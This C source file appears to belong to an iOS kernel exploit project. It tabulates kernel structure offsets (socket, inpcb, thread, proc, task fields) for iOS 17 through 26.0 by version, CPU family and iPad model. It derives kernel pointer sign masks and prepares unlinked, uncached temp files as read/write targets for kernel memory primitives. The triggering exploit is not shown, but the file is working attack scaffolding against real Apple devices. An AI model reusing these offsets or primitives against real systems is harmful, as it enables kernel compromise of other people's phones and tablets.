#include "clearsword_utils.h"

#include <errno.h>
#include <fcntl.h>
#include <mach/machine.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/utsname.h>
#include <unistd.h>

void* reverse_memmem(const void* haystack, size_t haystack_len, const void* needle, size_t needle_len) {
    if (needle_len == 0) return (void*)haystack;

    if (haystack_len < needle_len) return NULL;

    const char* h = (const char*)haystack;
    const char* n = (const char*)needle;

    for (size_t i = haystack_len - needle_len + 1; i-- > 0;) {
        if (memcmp(h + i, n, needle_len) == 0) {
            return (void*)(h + i);
        }
    }

    return NULL;
}

void hexdump(const void* data, size_t size) {
    char ascii[17];
    size_t i, j;
    ascii[16] = '\0';
    for (i = 0; i < size; ++i) {
        printf("%02X ", ((unsigned char*)data)[i]);
        if (((unsigned char*)data)[i] >= ' ' && ((unsigned char*)data)[i] <= '~') {
            ascii[i % 16] = ((unsigned char*)data)[i];
        } else {
            ascii[i % 16] = '.';
        }
        if ((i + 1) % 8 == 0 || i + 1 == size) {
            printf(" ");
            if ((i + 1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i + 1 == size) {
                ascii[(i + 1) % 16] = '\0';
                if ((i + 1) % 16 <= 8) {
                    printf(" ");
                }
                for (j = (i + 1) % 16; j < 16; ++j) {
                    printf("   ");
                }
                printf("|  %s \n", ascii);
            }
        }
    }
}

static int ios18_1_to_18_3_thread_t_ro_offset(uint64_t* offset) {
    uint32_t cpu_family = 0;
    size_t cpu_family_size = sizeof(cpu_family);
    if (sysctlbyname("hw.cpufamily", &cpu_family, &cpu_family_size, NULL, 0) != 0) {
        LOG_ERR("failed to read hw.cpufamily: %d", errno);
        return -1;
    }
    if (cpu_family_size != sizeof(cpu_family)) {
        LOG_ERR("unexpected hw.cpufamily size: %lu", cpu_family_size);
        return -1;
    }

    if (cpu_family == CPUFAMILY_ARM_LIGHTNING_THUNDER ||
        cpu_family == CPUFAMILY_ARM_FIRESTORM_ICESTORM) {
        *offset = 0x380;
    }

    LOG("hw.cpufamily: %#x, thread_t_ro: %#llx", cpu_family, *offset);
    return 0;
}

static int init_kernel_pointer_sign_mask(void) {
    uint32_t cpu_family = 0;
    size_t cpu_family_size = sizeof(cpu_family);
    if (sysctlbyname("hw.cpufamily", &cpu_family, &cpu_family_size, NULL, 0) != 0 ||
        cpu_family_size != sizeof(cpu_family)) {
        LOG_ERR("could not determine CPU family for kernel pointer decoding");
        return -1;
    }

    bool wide_kernel_va =
        cpu_family == CPUFAMILY_ARM_EVEREST_SAWTOOTH ||
        cpu_family == CPUFAMILY_ARM_COLL ||
        cpu_family == CPUFAMILY_ARM_IBIZA ||
        cpu_family == CPUFAMILY_ARM_TUPAI ||
        cpu_family == CPUFAMILY_ARM_TAHITI ||
        cpu_family == CPUFAMILY_ARM_DONAN;

    if (!wide_kernel_va &&
        (cpu_family == CPUFAMILY_ARM_FIRESTORM_ICESTORM ||
         cpu_family == CPUFAMILY_ARM_BLIZZARD_AVALANCHE)) {
        char machine[64] = {};
        size_t machine_size = sizeof(machine);
        int generation = 0, model = 0;
        if (sysctlbyname("hw.machine", machine, &machine_size, NULL, 0) != 0) {
            LOG_ERR("could not read hw.machine for kernel pointer decoding");
            return -1;
        }
        if (strncmp(machine, "iPad", 4) == 0) {
            if (sscanf(machine, "iPad%d,%d", &generation, &model) != 2) {
                LOG_ERR("could not distinguish iPad kernel pointer layout");
                return -1;
            }
            if (cpu_family == CPUFAMILY_ARM_FIRESTORM_ICESTORM) {
                wide_kernel_va = generation == 13 &&
                    ((model >= 4 && model <= 11) || model == 16 || model == 17);
            } else {
                wide_kernel_va = generation == 14 &&
                    ((model >= 3 && model <= 6) || model == 8 || model == 9);
            }
        }
    }

    g_offsets.kernel_pointer_sign_mask = wide_kernel_va
        ? 0xffff800000000000ULL
        : 0xffffff8000000000ULL;
    LOG("kernel pointer sign mask: %#llx",
        g_offsets.kernel_pointer_sign_mask);
    return 0;
}

// thanks wh1te4ver for offsets
int offsets_init(void) {
    char version[32] = {};
    size_t version_len = sizeof(version);
    sysctlbyname("kern.osproductversion", version, &version_len, NULL, 0);

    sscanf(version, "%d.%d", &g_offsets.ios_major_version, &g_offsets.ios_minor_version);
    LOG("Running on iOS %s", version);

    if (init_kernel_pointer_sign_mask() != 0) return -1;

    // same for all
    g_offsets.inpcb_inp_socket = 0x40;
    g_offsets.proc_p_ro = 0x18;
    g_offsets.proc_ro_task = 0x8;
    g_offsets.task_map = 0x28;
    if (OS_VERSION_AT_LEAST(26, 1)) {
        LOG_ERR("Unsupported version: %s", version);
        return -1;
    } else if (OS_VERSION_AT_LEAST(26, 0)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x23c;
        g_offsets.socket_so_background_thread = 0x298;
        g_offsets.thread_t_ro = 0x390;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(18, 0)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x254;
        g_offsets.socket_so_background_thread = 0x2b0;
        g_offsets.thread_t_ro = 0x378;  // TODO: this changes with 18.1, 18.4, 18.6 and different devices
        g_offsets.thread_ro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(17, 4)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x254;
        g_offsets.socket_so_background_thread = 0x2b0;
        g_offsets.thread_t_ro = 0x3a0;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(17, 1)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x24c;
        g_offsets.socket_so_background_thread = 0x2a8;
        g_offsets.thread_t_ro = 0x368;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else {
        g_offsets.inpcb_icmp6filt = 0x150;
        g_offsets.socket_so_count = 0x22c;
        g_offsets.socket_so_background_thread = 0x288;  // TODO: check
        g_offsets.thread_t_ro = 0x358;                  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x10;
    }

    if (g_offsets.ios_major_version == 18 && g_offsets.ios_minor_version >= 1 &&
        g_offsets.ios_minor_version <= 3 &&
        ios18_1_to_18_3_thread_t_ro_offset(&g_offsets.thread_t_ro) != 0) {
        return -1;
    }
    return 0;
}

char* get_device_machine(void) {
    // identify device
    if (g_ctx.device_machine[0] != '\0') {
        return g_ctx.device_machine;
    }

    struct utsname uts = {};
    uname(&uts);
    snprintf(g_ctx.device_machine, sizeof(g_ctx.device_machine), "%s", uts.machine);
    LOG("Running on %s", g_ctx.device_machine);
    return g_ctx.device_machine;
}

static void create_target_file(char* path) {
    FILE* fp = fopen(path, "wb");
    // default_file_content is set to random marker
    fwrite(g_ctx.default_file_content, 1, g_ctx.target_file_size, fp);
    fclose(fp);
}

void init_target_file(void) {
    // original does calloc, we've already allocated it in the global context, so set both to 0
    memset(g_ctx.read_file_path, 0, sizeof(g_ctx.read_file_path));
    memset(g_ctx.write_file_path, 0, sizeof(g_ctx.write_file_path));
    confstr(_CS_DARWIN_USER_TEMP_DIR, g_ctx.read_file_path, sizeof(g_ctx.read_file_path));
    confstr(_CS_DARWIN_USER_TEMP_DIR, g_ctx.write_file_path, sizeof(g_ctx.write_file_path));
    snprintf(g_ctx.read_file_path + strlen(g_ctx.read_file_path), sizeof(g_ctx.read_file_path) - strlen(g_ctx.read_file_path), "/%08x", arc4random());
    snprintf(g_ctx.write_file_path + strlen(g_ctx.write_file_path), sizeof(g_ctx.write_file_path) - strlen(g_ctx.write_file_path), "/%08x", arc4random());

    // creates file at temp
    create_target_file(g_ctx.read_file_path);
    create_target_file(g_ctx.write_file_path);

    g_ctx.read_fd = open(g_ctx.read_file_path, O_RDWR);
    g_ctx.write_fd = open(g_ctx.write_file_path, O_RDWR);

    LOG("read_fd: %x", g_ctx.read_fd);
    LOG("write_fd: %x", g_ctx.write_fd);

    // files will be deleted when fd is closed
    remove(g_ctx.read_file_path);
    remove(g_ctx.write_file_path);

    // no cache
    fcntl(g_ctx.read_fd, F_NOCACHE, 1);
    fcntl(g_ctx.write_fd, F_NOCACHE, 1);
}
